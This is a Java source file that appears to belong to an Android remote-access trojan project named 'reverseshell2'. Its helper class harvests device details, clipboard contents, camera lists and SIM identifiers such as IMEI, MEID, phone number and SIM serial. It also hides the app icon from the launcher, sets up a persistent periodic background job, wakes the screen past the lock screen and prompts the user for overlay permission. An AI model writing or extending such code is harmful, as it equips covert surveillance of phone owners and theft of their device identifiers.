package com.example.reverseshell2;

import android.app.Activity;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.job.JobInfo;
import android.app.job.JobScheduler;
import android.content.ClipData;
import android.content.ClipDescription;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.Camera;
import android.net.Uri;
import android.os.Build;
import android.provider.Settings;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Log;
import android.view.WindowManager;
import android.widget.Toast;

import androidx.annotation.RequiresApi;

import java.util.List;
import java.util.Locale;

import static android.content.Context.JOB_SCHEDULER_SERVICE;

public class functions {

    private final Context context;

    public functions(Context context) {
        this.context = context;
    }

    public String deviceInfo() {
        String ret = "--------------------------------------------\n";
        ret += "Manufacturer: " + android.os.Build.MANUFACTURER + "\n";
        ret += "Version/Release: " + android.os.Build.VERSION.RELEASE + "\n";
        ret += "Product: " + android.os.Build.PRODUCT + "\n";
        ret += "Model: " + android.os.Build.MODEL + "\n";
        ret += "Brand: " + android.os.Build.BRAND + "\n";
        ret += "Device: " + android.os.Build.DEVICE + "\n";
        ret += "Host: " + android.os.Build.HOST + "\n";
        ret += "--------------------------------------------\n";
        return ret;
    }

    public String readFromClipboard() {
        try {
            ClipboardManager clipboard = (ClipboardManager) context.getSystemService(Context.CLIPBOARD_SERVICE);
            if (clipboard != null && clipboard.hasPrimaryClip()) {
                ClipDescription description = clipboard.getPrimaryClipDescription();
                ClipData data = clipboard.getPrimaryClip();
                if (data != null && description != null && description.hasMimeType(ClipDescription.MIMETYPE_TEXT_PLAIN)) {
                    CharSequence text = data.getItemAt(0).getText();
                    return text == null ? null : text.toString();
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return null;
    }

    @SuppressWarnings("deprecation")
    public String get_numberOfCameras() {
        Camera.CameraInfo cameraInfo = new Camera.CameraInfo();
        StringBuilder camera_details = new StringBuilder();
        try {
            for (int i = 0; i < Camera.getNumberOfCameras(); i++) {
                Camera.getCameraInfo(i, cameraInfo);
                if (cameraInfo.facing == Camera.CameraInfo.CAMERA_FACING_FRONT) {
                    camera_details.append(i).append(" --  Front Camera\n");
                } else if (cameraInfo.facing == Camera.CameraInfo.CAMERA_FACING_BACK) {
                    camera_details.append(i).append(" --  Back Camera\n");
                }
            }
        } catch (Exception e) {
            camera_details.append("Unable to list cameras: ").append(e.getMessage()).append("\n");
        }
        return camera_details.toString();
    }

    @RequiresApi(api = Build.VERSION_CODES.LOLLIPOP)
    public void jobScheduler(Context context) {
        try {
            ComponentName componentName = new ComponentName(context, jobScheduler.class);
            JobInfo info = new JobInfo.Builder(123, componentName)
                    .setPersisted(true)
                    .setPeriodic(900000)
                    .build();
            JobScheduler scheduler = (JobScheduler) context.getSystemService(JOB_SCHEDULER_SERVICE);
            if (scheduler != null && scheduler.schedule(info) == JobScheduler.RESULT_SUCCESS) {
                Log.d("jobSchedulerTest", "Job scheduled");
            } else {
                Log.d("jobSchedulerTest", "Job scheduling failed");
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @SuppressWarnings("deprecation")
    public String getPhoneNumber(Context context) {
        StringBuilder out = new StringBuilder();
        try {
            TelephonyManager phoneMgr = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
            if (phoneMgr == null) {
                return "";
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                SubscriptionManager sm = (SubscriptionManager) context.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
                List<SubscriptionInfo> infos = sm != null ? sm.getActiveSubscriptionInfoList() : null;
                if (infos != null && !infos.isEmpty()) {
                    for (int i = 0; i < infos.size(); i++) {
                        SubscriptionInfo info = infos.get(i);
                        TelephonyManager subMgr = phoneMgr.createForSubscriptionId(info.getSubscriptionId());
                        if (i == 0) {
                            out.append("First Sim: ");
                        } else if (i == 1) {
                            out.append("Second Sim: ");
                        } else {
                            out.append("Sim ").append(i + 1).append(": ");
                        }
                        out.append("--------------------------");
                        out.append("\nCALL STATE : ").append(subMgr.getCallState());
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            try {
                                out.append("\nIMEI NUMBER : ").append(subMgr.getImei());
                            } catch (Exception e) {
                                out.append("\nIMEI NUMBER : not available");
                            }
                            try {
                                out.append("\nMEID NUMBER : ").append(subMgr.getMeid());
                            } catch (Exception e) {
                                out.append("\nMEID NUMBER : not available");
                            }
                        }
                        out.append("\nMOBILE NUMBER : ").append(subMgr.getLine1Number());
                        try {
                            out.append("\nSERIAL NUMBER : ").append(subMgr.getSimSerialNumber());
                        } catch (Exception e) {
                            out.append("\nSERIAL NUMBER : not available");
                        }
                        out.append("\nSIM OPERATOR NAME : ").append(subMgr.getSimOperatorName());
                        out.append("\nSIM STATE : ").append(subMgr.getSimState());
                        out.append("\nCOUNTRY ISO : ").append(subMgr.getSimCountryIso()).append("\n\n");
                    }
                }
            } else {
                out.append("CALL STATE : ").append(phoneMgr.getCallState()).append("\n");
                out.append("MOBILE NUMBER : ").append(phoneMgr.getLine1Number()).append("\n");
                out.append("SIM OPERATOR NAME : ").append(phoneMgr.getSimOperatorName()).append("\n");
                out.append("SIM STATE : ").append(phoneMgr.getSimState()).append("\n");
                out.append("COUNTRY ISO : ").append(phoneMgr.getSimCountryIso()).append("\n");
            }
        } catch (SecurityException e) {
            return "Permission denied: " + e.getMessage();
        } catch (Exception e) {
            return "Unable to read SIM details: " + e.getMessage();
        }
        return out.toString();
    }

    @SuppressWarnings("deprecation")
    public void getScreenUp(Activity activity) {
        activity.getWindow().addFlags(WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED);
    }

    public void hideAppIcon(Context context) {
        try {
            PackageManager p = context.getPackageManager();
            ComponentName componentName = new ComponentName(context, MainActivity.class);
            p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public void unHideAppIcon(Context context) {
        try {
            PackageManager p = context.getPackageManager();
            ComponentName componentName = new ComponentName(context, MainActivity.class);
            p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public void overlayChecker(Context context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(context)) {
            Intent intent;
            if ("xiaomi".equals(Build.MANUFACTURER.toLowerCase(Locale.ROOT))) {
                intent = new Intent("miui.intent.action.APP_PERM_EDITOR");
                intent.setClassName("com.miui.securitycenter",
                        "com.miui.permcenter.permissions.PermissionsEditorActivity");
                intent.putExtra("extra_pkgname", context.getPackageName());
                Toast.makeText(context, "Enable the display pop-up windows while running in background option", Toast.LENGTH_SHORT).show();
            } else {
                intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + context.getPackageName()));
            }
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            try {
                context.startActivity(intent);
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
    }

    public void createNotiChannel(Context context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel notificationChannel = new NotificationChannel("channelid",
                    "Background service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = context.getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(notificationChannel);
            }
        }
    }
}
